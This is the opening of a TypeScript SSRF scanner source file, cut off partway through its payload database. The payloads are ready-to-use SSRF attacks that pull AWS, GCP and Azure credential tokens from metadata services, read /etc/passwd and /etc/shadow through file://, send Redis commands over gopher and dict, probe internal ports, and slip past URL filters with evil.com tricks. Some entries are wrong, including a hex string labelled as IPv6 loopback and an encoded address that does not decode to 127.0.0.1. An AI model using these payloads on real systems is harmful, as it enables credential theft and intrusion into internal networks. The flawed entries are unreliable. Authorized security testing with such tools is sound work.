/**
 * Server-Side Request Forgery (SSRF) Vulnerability Scanner
 * PRODUCTION-READY Implementation with Real HTTP Testing
 * 
 * Features:
 * - Real HTTP requests to target endpoints with SSRF payloads
 * - Timing-based blind SSRF detection with baseline comparison
 * - Response content analysis for cloud metadata, internal services
 * - Internal IP/hostname testing (localhost, 127.0.0.1, 10.x, 172.16-31.x, 192.168.x)
 * - Cloud metadata endpoint testing (AWS 169.254.169.254, GCP, Azure)
 * - URL encoding and bypass technique testing
 * - Redirect-based SSRF detection
 * - Protocol smuggling attempts (file://, gopher://, dict://)
 * - DNS rebinding indicators
 */

import { serve } from 'bun';

// ============================================================================
// Types and Interfaces
// ============================================================================

interface ScanRequest {
  target: string;
  method?: 'GET' | 'POST';
  headers?: Record<string, string>;
  body?: string | Record<string, unknown>;
  params?: Record<string, string>;
  scanTypes?: string[];
  timeout?: number;
  callbackUrl?: string;
  oobCallbackUrl?: string;
  // New options for production scanning
  delayThreshold?: number;      // ms threshold for timing attacks
  maxConcurrent?: number;       // concurrent request limit
  followRedirects?: boolean;    // follow redirects during test
}

interface SsrfTestPayload {
  id: string;
  payload: string;
  category: string;
  subcategory: string;
  targetHost: string;
  targetPort?: number;
  description: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  bypassTechnique: string;
  expectedBehavior: string;
  // Production fields
  isBlind: boolean;             // Requires timing analysis
  expectedDelayMs?: number;     // Expected delay for blind detection
  contentIndicators?: RegExp[];  // Patterns to detect in response
}

interface SSRFTestResult {
  payloadId: string;
  payload: string;
  url: string;
  statusCode: number;
  responseTimeMs: number;
  bodyLength: number;
  bodySnippet: string;
  headers: Record<string, string>;
  redirectUrl?: string;
  error?: string;
  // Detection results
  isVulnerable: boolean;
  confidence: number;
  evidence: string;
  detectionMethod: 'content' | 'timing' | 'status' | 'redirect' | 'error-message';
}

interface Vulnerability {
  id: string;
  type: string;
  subtype: string;
  parameter: string;
  payload: string;
  evidence: string;
  confidence: number;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  targetAccessed?: string;
  remediation: string;
  requestUrl: string;
  responseSnippet: string;
  responseTimeMs: number;
  detectionMethod: string;
  timestamp: string;
}

interface ScanResult {
  success: boolean;
  target: string;
  timestamp: string;
  duration: number;
  vulnerabilities: Vulnerability[];
  summary: {
    totalVulns: number;
    critical: number;
    high: number;
    medium: number;
    low: number;
    info: number;
  };
  scannedParameters: number;
  testedPayloads: number;
  baselineResponseTime: number;
  testResults: SSRFTestResult[];
  error?: string;
}

interface BaselineResult {
  statusCode: number;
  responseTimeMs: number;
  bodyLength: number;
  bodyHash: string; // Simple hash for comparison
  headers: Record<string, string>;
}

// ============================================================================
// Production SSRF Payload Database
// ============================================================================

const SSRF_PAYLOADS: SsrfTestPayload[] = [
  // ==========================================================================
  // LOCALHOST / LOOPBACK ATTACKS - Critical Severity
  // ==========================================================================
  {
    id: 'ssrf-local-001',
    payload: 'http://127.0.0.1',
    category: 'localhost',
    subcategory: 'ipv4-loopback',
    targetHost: '127.0.0.1',
    description: 'Localhost IPv4 direct access',
    severity: 'critical',
    bypassTechnique: 'direct-ip',
    expectedBehavior: 'Server makes request to localhost',
    isBlind: false,
    contentIndicators: [/localhost/i, /127\.0\.0\.1/i, /root/i, /admin/i]
  },
  {
    id: 'ssrf-local-002',
    payload: 'http://127.0.0.1:80',
    category: 'localhost',
    subcategory: 'ipv4-loopback-port',
    targetHost: '127.0.0.1',
    targetPort: 80,
    description: 'Localhost IPv4 with explicit port',
    severity: 'critical',
    bypassTechnique: 'direct-ip-port',
    expectedBehavior: 'Server makes request to localhost:80',
    isBlind: false,
    contentIndicators: [/localhost/i, /127\.0\.0\.1/i]
  },
  {
    id: 'ssrf-local-003',
    payload: 'http://127.0.0.1:22',
    category: 'localhost',
    subcategory: 'ipv4-ssh-port',
    targetHost: '127.0.0.1',
    targetPort: 22,
    description: 'SSH service port probe',
    severity: 'high',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'SSH banner or connection refused',
    isBlind: true,
    expectedDelayMs: 3000,
    contentIndicators: [/SSH/i, /OpenSSH/i, /Protocol mismatch/i]
  },
  {
    id: 'ssrf-local-004',
    payload: 'http://[::1]',
    category: 'localhost',
    subcategory: 'ipv6-loopback',
    targetHost: '::1',
    description: 'IPv6 loopback address',
    severity: 'critical',
    bypassTechnique: 'ipv6',
    expectedBehavior: 'Server makes request to IPv6 localhost',
    isBlind: false,
    contentIndicators: [/localhost/i, /\[::1\]/i]
  },
  {
    id: 'ssrf-local-005',
    payload: 'http://[::]:80/',
    category: 'localhost',
    subcategory: 'ipv6-unspecified',
    targetHost: '::',
    targetPort: 80,
    description: 'IPv6 unspecified address (all interfaces)',
    severity: 'critical',
    bypassTechnique: 'ipv6-wildcard',
    expectedBehavior: 'Binds to all interfaces',
    isBlind: false
  },
  {
    id: 'ssrf-local-006',
    payload: 'http://0.0.0.0',
    category: 'localhost',
    subcategory: 'ipv4-unspecified',
    targetHost: '0.0.0.0',
    description: 'IPv4 unspecified address',
    severity: 'high',
    bypassTechnique: 'ipv4-wildcard',
    expectedBehavior: 'Resolves to localhost on many systems',
    isBlind: false
  },
  {
    id: 'ssrf-local-007',
    payload: 'http://localhost',
    category: 'localhost',
    subcategory: 'hostname',
    targetHost: 'localhost',
    description: 'Hostname localhost resolution',
    severity: 'high',
    bypassTechnique: 'hostname',
    expectedBehavior: 'DNS resolution to 127.0.0.1',
    isBlind: false,
    contentIndicators: [/localhost/i, /127\.0\.0\.1/i]
  },
  {
    id: 'ssrf-local-008',
    payload: 'http://localhost:8080',
    category: 'localhost',
    subcategory: 'hostname-port',
    targetHost: 'localhost',
    targetPort: 8080,
    description: 'Localhost with common dev port',
    severity: 'high',
    bypassTechnique: 'hostname-port',
    expectedBehavior: 'Probe local development server',
    isBlind: true,
    expectedDelayMs: 2000
  },
  {
    id: 'ssrf-local-009',
    payload: 'http://127.0.1.1',
    category: 'localhost',
    subcategory: 'ipv4-variation',
    targetHost: '127.0.1.1',
    description: 'Loopback variation (Ubuntu default)',
    severity: 'high',
    bypassTechnique: 'ip-variation',
    expectedBehavior: 'Some systems resolve to loopback',
    isBlind: false
  },
  {
    id: 'ssrf-local-010',
    payload: 'http://127.1',
    category: 'localhost',
    subcategory: 'ipv4-shorthand',
    targetHost: '127.1',
    description: 'Shorthand notation for 127.0.0.1',
    severity: 'medium',
    bypassTechnique: 'ip-shorthand',
    expectedBehavior: 'Some parsers accept shorthand',
    isBlind: false
  },

  // ==========================================================================
  // IP ADDRESS ENCODING BYPASSES
  // ==========================================================================
  {
    id: 'ssrf-enc-001',
    payload: 'http://0x7f000001',
    category: 'bypass',
    subcategory: 'hex-encoding',
    targetHost: '127.0.0.1',
    description: 'Hexadecimal IP encoding (127.0.0.1)',
    severity: 'critical',
    bypassTechnique: 'hex-encoding',
    expectedBehavior: 'Bypasses IP regex filters',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i, /localhost/i]
  },
  {
    id: 'ssrf-enc-002',
    payload: 'http://0x7f.0.0.1',
    category: 'bypass',
    subcategory: 'mixed-hex',
    targetHost: '127.0.0.1',
    description: 'Mixed hex/decimal octet encoding',
    severity: 'high',
    bypassTechnique: 'mixed-encoding',
    expectedBehavior: 'Partial hex bypasses some filters',
    isBlind: false
  },
  {
    id: 'ssrf-enc-003',
    payload: 'http://2130706433',
    category: 'bypass',
    subcategory: 'decimal-ip',
    targetHost: '127.0.0.1',
    description: 'Decimal IP representation (127.0.0.1)',
    severity: 'critical',
    bypassTechnique: 'decimal-encoding',
    expectedBehavior: 'Integer IP accepted by some parsers',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i, /localhost/i]
  },
  {
    id: 'ssrf-enc-004',
    payload: 'http://017700000001',
    category: 'bypass',
    subcategory: 'octal-encoding',
    targetHost: '127.0.0.1',
    description: 'Octal IP encoding',
    severity: 'high',
    bypassTechnique: 'octal-encoding',
    expectedBehavior: 'Octal bypasses decimal-only checks',
    isBlind: false
  },
  {
    id: 'ssrf-enc-005',
    payload: 'http://0x7f000001:80',
    category: 'bypass',
    subcategory: 'hex-with-port',
    targetHost: '127.0.0.1',
    targetPort: 80,
    description: 'Hex IP with port specification',
    severity: 'critical',
    bypassTechnique: 'hex-port',
    expectedBehavior: 'Hex encoding with port bypass',
    isBlind: false
  },
  {
    id: 'ssrf-enc-006',
    payload: 'http://%30%37%37%2E%30%2E%30%2E%30%31',
    category: 'bypass',
    subcategory: 'url-encode-octets',
    targetHost: '127.0.0.1',
    description: 'URL-encoded octet digits',
    severity: 'high',
    bypassTechnique: 'url-encoding',
    expectedBehavior: 'Double decoding bypass',
    isBlind: false
  },

  // ==========================================================================
  // CLOUD METADATA ENDPOINTS - Critical (Real Cloud Credential Exposure)
  // ==========================================================================
  {
    id: 'ssrf-cloud-001',
    payload: 'http://169.254.169.254/latest/meta-data/',
    category: 'cloud-metadata',
    subcategory: 'aws-metadata',
    targetHost: '169.254.169.254',
    description: 'AWS EC2 metadata endpoint (root)',
    severity: 'critical',
    bypassTechnique: 'cloud-linklocal',
    expectedBehavior: 'Expose AWS instance metadata',
    isBlind: false,
    contentIndicators: [
      /ami-id/i, /instance-id/i, /hostname/i, /public-keys/i,
      /security-groups/i, /reservation-id/i, /ami-launch-index/i,
      /"code"/i, /"lastUpdated"/i, /"region"/i, /"accountId"/i,
      /ami-[a-f0-9]+/i, /i-[a-f0-9]{8,}/i
    ]
  },
  {
    id: 'ssrf-cloud-002',
    payload: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    category: 'cloud-metadata',
    subcategory: 'aws-iam-roles',
    targetHost: '169.254.169.254',
    description: 'AWS IAM security credentials listing',
    severity: 'critical',
    bypassTechnique: 'cloud-linklocal',
    expectedBehavior: 'List IAM roles attached to instance',
    isBlind: false,
    contentIndicators: [/[A-Z][A-Za-z0-9_-]+/, /"Code"/i, /"LastUpdated"/i, /"Type"/i, /"AccessKeyId"/i]
  },
  {
    id: 'ssrf-cloud-003',
    payload: 'http://169.254.169.254/latest/user-data/',
    category: 'cloud-metadata',
    subcategory: 'aws-userdata',
    targetHost: '169.254.169.254',
    description: 'AWS EC2 user-data endpoint',
    severity: 'critical',
    bypassTechnique: 'cloud-linklocal',
    expectedBehavior: 'Expose user-data (often contains secrets)',
    isBlind: false,
    contentIndicators: [/#cloud-config/i, /password/i, /secret/i, /key/i, /token/i, /-----BEGIN/i]
  },
  {
    id: 'ssrf-cloud-004',
    payload: 'http://169.254.169.254/latest/dynamic/instance-identity/document',
    category: 'cloud-metadata',
    subcategory: 'aws-identity-doc',
    targetHost: '169.254.169.254',
    description: 'AWS instance identity document',
    severity: 'high',
    bypassTechnique: 'cloud-linklocal',
    expectedBehavior: 'Full instance identity exposure',
    isBlind: false,
    contentIndicators: [/"accountId"/i, /"instanceId"/i, /"region"/i, /"availabilityZone"/i]
  },
  {
    id: 'ssrf-cloud-005',
    payload: 'http://metadata.google.internal/computeMetadata/v1/',
    category: 'cloud-metadata',
    subcategory: 'gcp-metadata-root',
    targetHost: 'metadata.google.internal',
    description: 'GCP metadata root endpoint',
    severity: 'critical',
    bypassTechnique: 'cloud-hostname',
    expectedBehavior: 'Expose GCP instance metadata',
    isBlind: false,
    contentIndicators: [/project/, /instance/, /service-accounts/, /snapshot/, /disk/]
  },
  {
    id: 'ssrf-cloud-006',
    payload: 'http://metadata.google.internal/computeMetadata/v1/project/attributes/',
    category: 'cloud-metadata',
    subcategory: 'gcp-project-attrs',
    targetHost: 'metadata.google.internal',
    description: 'GCP project attributes (may contain secrets)',
    severity: 'critical',
    bypassTechnique: 'cloud-hostname',
    expectedBehavior: 'Project-level attributes exposure',
    isBlind: false,
    contentIndicators: [/ssh-keys/i, /startup-script/i, /project-id/i]
  },
  {
    id: 'ssrf-cloud-007',
    payload: 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
    category: 'cloud-metadata',
    subcategory: 'gcp-service-account-token',
    targetHost: 'metadata.google.internal',
    description: 'GCP default service account token',
    severity: 'critical',
    bypassTechnique: 'cloud-hostname',
    expectedBehavior: 'OAuth2 token exposure',
    isBlind: false,
    contentIndicators: [/"access_token"/i, /"expires_in"/i, /"token_type"/i, /ya29\.[a-zA-Z0-9_-]+/i]
  },
  {
    id: 'ssrf-cloud-008',
    payload: 'http://169.254.169.254/metadata/instance?api-version=2017-08-01',
    category: 'cloud-metadata',
    subcategory: 'azure-metadata',
    targetHost: '169.254.169.254',
    description: 'Azure Instance Metadata Service (IMDS)',
    severity: 'critical',
    bypassTechnique: 'cloud-linklocal',
    expectedBehavior: 'Azure VM metadata exposure',
    isBlind: false,
    contentIndicators: [/"name"/i, /"location"/i, /"subscriptionId"/i, /"resourceGroupName"/i, /"vmId"/i]
  },
  {
    id: 'ssrf-cloud-009',
    payload: 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/',
    category: 'cloud-metadata',
    subcategory: 'azure-managed-identity',
    targetHost: '169.254.169.254',
    description: 'Azure managed identity OAuth token',
    severity: 'critical',
    bypassTechnique: 'cloud-linklocal',
    expectedBehavior: 'Managed identity token exposure',
    isBlind: false,
    contentIndicators: [/"access_token"/i, /"expires_on"/i, /"resource"/i, /eyJ[a-zA-Z0-9_-]+/i]
  },
  {
    id: 'ssrf-cloud-010',
    payload: 'http://100.100.100.200/latest/meta-data/',
    category: 'cloud-metadata',
    subcategory: 'alibaba-metadata',
    targetHost: '100.100.100.200',
    description: 'Alibaba Cloud metadata endpoint',
    severity: 'high',
    bypassTechnique: 'cloud-linklocal',
    expectedBehavior: 'Alibaba ECS metadata exposure',
    isBlind: false,
    contentIndicators: [/instance-id/i, /image-id/i, /zone-id/i, /owner-id/i]
  },

  // ==========================================================================
  // PRIVATE NETWORK SCANNING - RFC1918 Addresses
  // ==========================================================================
  {
    id: 'ssrf-private-001',
    payload: 'http://10.0.0.1',
    category: 'private-network',
    subcategory: 'class-a',
    targetHost: '10.0.0.1',
    description: 'RFC1918 Class A private network',
    severity: 'high',
    bypassTechnique: 'private-ip',
    expectedBehavior: 'Internal network access',
    isBlind: true,
    expectedDelayMs: 2000
  },
  {
    id: 'ssrf-private-002',
    payload: 'http://10.0.0.1:8080',
    category: 'private-network',
    subcategory: 'class-a-port',
    targetHost: '10.0.0.1',
    targetPort: 8080,
    description: 'Class A with common service port',
    severity: 'high',
    bypassTechnique: 'private-ip-port',
    expectedBehavior: 'Internal web service probe',
    isBlind: true,
    expectedDelayMs: 3000
  },
  {
    id: 'ssrf-private-003',
    payload: 'http://172.16.0.1',
    category: 'private-network',
    subcategory: 'class-b',
    targetHost: '172.16.0.1',
    description: 'RFC1918 Class B private network',
    severity: 'high',
    bypassTechnique: 'private-ip',
    expectedBehavior: 'Internal network access',
    isBlind: true,
    expectedDelayMs: 2000
  },
  {
    id: 'ssrf-private-004',
    payload: 'http://172.16.0.1:3306',
    category: 'private-network',
    subcategory: 'class-b-mysql',
    targetHost: '172.16.0.1',
    targetPort: 3306,
    description: 'Class B MySQL port probe',
    severity: 'high',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Database service fingerprinting',
    isBlind: true,
    expectedDelayMs: 3000,
    contentIndicators: [/mysql/i, /5\.\d+\.\d+/, /protocol.*10/i]
  },
  {
    id: 'ssrf-private-005',
    payload: 'http://192.168.0.1',
    category: 'private-network',
    subcategory: 'class-c',
    targetHost: '192.168.0.1',
    description: 'RFC1918 Class C private network',
    severity: 'high',
    bypassTechnique: 'private-ip',
    expectedBehavior: 'Internal network access (common gateway)',
    isBlind: true,
    expectedDelayMs: 2000
  },
  {
    id: 'ssrf-private-006',
    payload: 'http://192.168.1.1',
    category: 'private-network',
    subcategory: 'router-gateway',
    targetHost: '192.168.1.1',
    description: 'Common router/gateway address',
    severity: 'high',
    bypassTechnique: 'private-ip',
    expectedBehavior: 'Router admin panel access',
    isBlind: false,
    contentIndicators: [/router/i, /admin/i, /login/i, /password/i, /wan/i, /lan/i]
  },
  {
    id: 'ssrf-private-007',
    payload: 'http://192.168.1.1:8080',
    category: 'private-network',
    subcategory: 'router-alt-port',
    targetHost: '192.168.1.1',
    targetPort: 8080,
    description: 'Router alternative admin port',
    severity: 'medium',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Alternative router interface',
    isBlind: true,
    expectedDelayMs: 2500
  },

  // ==========================================================================
  // COMMON INTERNAL SERVICE PORTS
  // ==========================================================================
  {
    id: 'ssrf-port-001',
    payload: 'http://127.0.0.1:6379',
    category: 'internal-services',
    subcategory: 'redis',
    targetHost: '127.0.0.1',
    targetPort: 6379,
    description: 'Redis database server',
    severity: 'critical',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Redis service info disclosure',
    isBlind: false,
    contentIndicators: [/redis_version/i, /# Server/i, /redis_bits/i, /NOAUTH/i]
  },
  {
    id: 'ssrf-port-002',
    payload: 'http://127.0.0.1:3306',
    category: 'internal-services',
    subcategory: 'mysql',
    targetHost: '127.0.0.1',
    targetPort: 3306,
    description: 'MySQL/MariaDB database',
    severity: 'critical',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Database protocol handshake',
    isBlind: false,
    contentIndicators: [/mysql/i, /5\.\d+\.\d+/, /8\.\d+\.\d+/, /host .*is not allowed/i]
  },
  {
    id: 'ssrf-port-003',
    payload: 'http://127.0.0.1:5432',
    category: 'internal-services',
    subcategory: 'postgresql',
    targetHost: '127.0.0.1',
    targetPort: 5432,
    description: 'PostgreSQL database',
    severity: 'critical',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'PostgreSQL protocol response',
    isBlind: false,
    contentIndicators: [/postgresql/i, /3\.0/i, /authentication/i, /md5/i]
  },
  {
    id: 'ssrf-port-004',
    payload: 'http://127.0.0.1:27017',
    category: 'internal-services',
    subcategory: 'mongodb',
    targetHost: '127.0.0.1',
    targetPort: 27017,
    description: 'MongoDB database',
    severity: 'critical',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'MongoDB wire protocol',
    isBlind: true,
    expectedDelayMs: 2000
  },
  {
    id: 'ssrf-port-005',
    payload: 'http://127.0.0.1:9200',
    category: 'internal-services',
    subcategory: 'elasticsearch',
    targetHost: '127.0.0.1',
    targetPort: 9200,
    description: 'Elasticsearch REST API',
    severity: 'high',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Elasticsearch cluster info',
    isBlind: false,
    contentIndicators: [/cluster_name/i, /"name"/i, /"version"/i, /"status"/i, /elasticsearch/i]
  },
  {
    id: 'ssrf-port-006',
    payload: 'http://127.0.0.1:9090',
    category: 'internal-services',
    subcategory: 'prometheus',
    targetHost: '127.0.0.1',
    targetPort: 9090,
    description: 'Prometheus monitoring',
    severity: 'high',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Metrics dashboard access',
    isBlind: false,
    contentIndicators: [/prometheus/i, /metrics/i, /targets/i, /alerts/i, /graph/i]
  },
  {
    id: 'ssrf-port-007',
    payload: 'http://127.0.0.1:11211',
    category: 'internal-services',
    subcategory: 'memcached',
    targetHost: '127.0.0.1',
    targetPort: 11211,
    description: 'Memcached cache server',
    severity: 'high',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Cache stats exposure',
    isBlind: true,
    expectedDelayMs: 2000
  },
  {
    id: 'ssrf-port-008',
    payload: 'http://127.0.0.1:5672',
    category: 'internal-services',
    subcategory: 'rabbitmq',
    targetHost: '127.0.0.1',
    targetPort: 5672,
    description: 'RabbitMQ message broker',
    severity: 'medium',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'AMQP protocol handshake',
    isBlind: true,
    expectedDelayMs: 2000
  },
  {
    id: 'ssrf-port-009',
    payload: 'http://127.0.0.1:8500',
    category: 'internal-services',
    subcategory: 'consul',
    targetHost: '127.0.0.1',
    targetPort: 8500,
    description: 'Consul service discovery',
    severity: 'high',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Service catalog exposure',
    isBlind: false,
    contentIndicators: [/consul/i, /services/i, /nodes/i, /health/i]
  },
  {
    id: 'ssrf-port-010',
    payload: 'http://127.0.0.1:2379',
    category: 'internal-services',
    subcategory: 'etcd',
    targetHost: '127.0.0.1',
    targetPort: 2379,
    description: 'etcd key-value store',
    severity: 'high',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Kubernetes/Docker config exposure',
    isBlind: false,
    contentIndicators: [/etcdserver/i, /cluster/i, /members/i, /version/i]
  },
  {
    id: 'ssrf-port-011',
    payload: 'http://127.0.0.1:4873',
    category: 'internal-services',
    subcategory: 'verdaccio',
    targetHost: '127.0.0.1',
    targetPort: 4873,
    description: 'Verdaccio npm registry',
    severity: 'medium',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Private npm registry access',
    isBlind: false,
    contentIndicators: [/verdaccio/i, /npm/i, /registry/i, /package/i]
  },
  {
    id: 'ssrf-port-012',
    payload: 'http://127.0.0.1:8081',
    category: 'internal-services',
    subcategory: 'nexus',
    targetHost: '127.0.0.1',
    targetPort: 8081,
    description: 'Nexus Repository Manager',
    severity: 'medium',
    bypassTechnique: 'port-scan',
    expectedBehavior: 'Artifact repository access',
    isBlind: false,
    contentIndicators: [/nexus/i, /repository/i, /maven/i, /npm/i]
  },

  // ==========================================================================
  // URL PARSING BYPASS TECHNIQUES
  // ==========================================================================
  {
    id: 'ssrf-bypass-001',
    payload: 'http://evil.com@127.0.0.1',
    category: 'bypass',
    subcategory: 'auth-bypass',
    targetHost: '127.0.0.1',
    description: 'Auth section URL bypass (@ symbol)',
    severity: 'critical',
    bypassTechnique: 'auth-injection',
    expectedBehavior: 'Parser uses host after @',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i, /localhost/i]
  },
  {
    id: 'ssrf-bypass-002',
    payload: 'http://evil.com#@127.0.0.1',
    category: 'bypass',
    subcategory: 'fragment-bypass',
    targetHost: '127.0.0.1',
    description: 'Fragment bypass (#@ trick)',
    severity: 'high',
    bypassTechnique: 'fragment-injection',
    expectedBehavior: 'Fragment ignored by some parsers',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-003',
    payload: 'http://127.0.0.1%23.evil.com',
    category: 'bypass',
    subcategory: 'fragment-trick',
    targetHost: '127.0.0.1',
    description: 'Encoded fragment before domain',
    severity: 'high',
    bypassTechnique: 'url-encoding',
    expectedBehavior: '%23 decoded to # after validation',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-004',
    payload: 'http://127.0.0.1%00.evil.com',
    category: 'bypass',
    subcategory: 'null-byte',
    targetHost: '127.0.0.1',
    description: 'Null byte injection',
    severity: 'critical',
    bypassTechnique: 'null-byte',
    expectedBehavior: 'String termination at null byte',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i]
  },
  {
    id: 'ssrf-bypass-005',
    payload: 'http://127.0.0.1:.evil.com',
    category: 'bypass',
    subcategory: 'port-confusion',
    targetHost: '127.0.0.1',
    description: 'Port confusion with dot',
    severity: 'medium',
    bypassTechnique: 'port-obfuscation',
    expectedBehavior: 'Parser misinterprets port',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-006',
    payload: 'http://127.0.0.1:/evil.com',
    category: 'bypass',
    subcategory: 'empty-port',
    targetHost: '127.0.0.1',
    description: 'Empty port with trailing data',
    severity: 'medium',
    bypassTechnique: 'port-obfuscation',
    expectedBehavior: 'Empty port tricks parser',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-007',
    payload: 'http://127.0.0.1..evil.com',
    category: 'bypass',
    subcategory: 'dot-duplication',
    targetHost: '127.0.0.1',
    description: 'Double dot DNS traversal',
    severity: 'medium',
    bypassTechnique: 'dns-traversal',
    expectedBehavior: 'DNS resolution quirks',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-008',
    payload: 'https://127.0.0.1',
    category: 'bypass',
    subcategory: 'https-to-http',
    targetHost: '127.0.0.1',
    description: 'HTTPS scheme (may downgrade)',
    severity: 'high',
    bypassTechnique: 'scheme-switch',
    expectedBehavior: 'SSL verification bypass',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-009',
    payload: 'http://127.0.0.1./',
    category: 'bypass',
    subcategory: 'trailing-dot',
    targetHost: '127.0.0.1',
    description: 'Trailing dot in hostname',
    severity: 'high',
    bypassTechnique: 'dns-normalization',
    expectedBehavior: 'FQDN normalization bypasses filter',
    isBlind: false,
    contentIndicators: [/127\.0\.0\.1/i, /localhost/i]
  },
  {
    id: 'ssrf-bypass-010',
    payload: 'http://127.0.0.1#',
    category: 'bypass',
    subcategory: 'trailing-hash',
    targetHost: '127.0.0.1',
    description: 'Trailing fragment character',
    severity: 'medium',
    bypassTechnique: 'fragment-truncation',
    expectedBehavior: 'Fragment stripped after check',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-011',
    payload: 'http://127.0.0.1/',
    category: 'bypass',
    subcategory: 'trailing-slash',
    targetHost: '127.0.0.1',
    description: 'Trailing slash variation',
    severity: 'medium',
    bypassTechnique: 'path-variation',
    expectedBehavior: 'Path changes parsing behavior',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-012',
    payload: 'http://127.0.0.1///',
    category: 'bypass',
    subcategory: 'multiple-slashes',
    targetHost: '127.0.0.1',
    description: 'Multiple path slashes',
    severity: 'low',
    bypassTechnique: 'path-obfuscation',
    expectedBehavior: 'Path normalization issues',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-013',
    payload: 'http://\\127.0.0.1\\',
    category: 'bypass',
    subcategory: 'backslash-host',
    targetHost: '127.0.0.1',
    description: 'Backslash as separator (Windows)',
    severity: 'medium',
    bypassTechnique: 'os-specific',
    expectedBehavior: 'Windows path handling',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-014',
    payload: 'http://127.0.0.1\t.evil.com',
    category: 'bypass',
    subcategory: 'tab-injection',
    targetHost: '127.0.0.1',
    description: 'Tab character in hostname',
    severity: 'high',
    bypassTechnique: 'whitespace-injection',
    expectedBehavior: 'Tab truncates hostname',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-015',
    payload: 'http://127.0.0.1\n.evil.com',
    category: 'bypass',
    subcategory: 'newline-injection',
    targetHost: '127.0.0.1',
    description: 'Newline in hostname (HTTP header split)',
    severity: 'critical',
    bypassTechnique: 'header-injection',
    expectedBehavior: 'CR/LF breaks HTTP parsing',
    isBlind: false
  },
  {
    id: 'ssrf-bypass-016',
    payload: 'http://0x7f0:1',
    category: 'bypass',
    subcategory: 'shorthand-ipv6',
    targetHost: '127.0.0.1',
    description: 'IPv6 shorthand that resolves to 127.0.0.1',
    severity: 'high',
    bypassTechnique: 'ipv6-mapping',
    expectedBehavior: 'IPv4-mapped IPv6 address',
    isBlind: false
  },

  // ==========================================================================
  // PROTOCOL SMUGGLING
  // ==========================================================================
  {
    id: 'ssrf-proto-001',
    payload: 'file:///etc/passwd',
    category: 'protocol-smuggling',
    subcategory: 'file-protocol',
    targetHost: '',
    description: 'File protocol - read local files',
    severity: 'critical',
    bypassTechnique: 'protocol-change',
    expectedBehavior: 'Read arbitrary local files',
    isBlind: false,
    contentIndicators: [
      /root:.*:0:0:/, /\/bin\/bash/, /\/bin\/sh/,
      /daemon:.*:/, /nobody:.*:/
    ]
  },
  {
    id: 'ssrf-proto-002',
    payload: 'file:///etc/hosts',
    category: 'protocol-smuggling',
    subcategory: 'file-protocol',
    targetHost: '',
    description: 'File protocol - hosts file',
    severity: 'high',
    bypassTechnique: 'protocol-change',
    expectedBehavior: 'Read system hosts file',
    isBlind: false,
    contentIndicators: [/localhost/i, /127\.0\.0\.1/i, /nameserver/i]
  },
  {
    id: 'ssrf-proto-003',
    payload: 'file:///etc/shadow',
    category: 'protocol-smuggling',
    subcategory: 'file-protocol-shadow',
    targetHost: '',
    description: 'File protocol - shadow file (root required)',
    severity: 'critical',
    bypassTechnique: 'protocol-change',
    expectedBehavior: 'Read password hashes',
    isBlind: false,
    contentIndicators: [/root:.*:/, /\$[156]\$[a-zA-Z0-9\$\.\/]+/]
  },
  {
    id: 'ssrf-proto-004',
    payload: 'dict://127.0.0.1:6379/INFO',
    category: 'protocol-smuggling',
    subcategory: 'dict-redis',
    targetHost: '127.0.0.1',
    targetPort: 6379,
    description: 'Dict protocol - Redis INFO command',
    severity: 'critical',
    bypassTechnique: 'protocol-change',
    expectedBehavior: 'Extract Redis info via dict://',
    isBlind: false,
    contentIndicators: [/redis_version/i, /used_memory/i, /connected_clients/i, /total_commands_processed/i]
  },
  {
    id: 'ssrf-proto-005',
    payload: 'gopher://127.0.0.1:6379/_INFO',
    category: 'protocol-smuggling',
    subcategory: 'gopher-redis',
    targetHost: '127.0.0.1',
    targetPort: 6379,
    description: 'Gopher protocol - Redis command injection',
    severity: 'critical',
    bypassTechnique: 'protocol-change',
    expectedBehavior: 'Send raw Redis commands via gopher',
    isBlind: false,
    contentIndicators: [/redis_version/i, /# Server/i, /# Clients/i]
  },
  {
    id: 'ssrf-proto-006',
    payload: 'gopher://127.0.0.1:25/_HELO%20test',
    category: 'protocol-smuggling',
    subcategory: 'gopher-smtp',
    targetHost: '127.0.0.1',
    targetPort: 25,
    description: 'Gopher protocol - SMTP interaction',
    severity: 'high',
    bypassTechnique: 'protocol-change',
    expectedBehavior: 'SMTP server fingerprinting',
    isBlind: false,
    contentIndicators: [/220/i, /SMTP/i, /ESMTP/i, /Postfix/i, /Sendmail/i]
  },
  {
    id: 'ssrf-proto-007',
    payload: 'gopher://127.0.0.1:27017/_',
    category: 'protocol-smuggling',
    subcategory: 'gopher-mongodb',
    targetHost: '127.0.0.1',
    targetPort: 27017,
    description: 'Gopher protocol - MongoDB probe',
    severity: 'high',
    bypassTechnique: 'protocol-change',
    expectedBehavior: 'MongoDB raw socket access',
    isBlind: true,
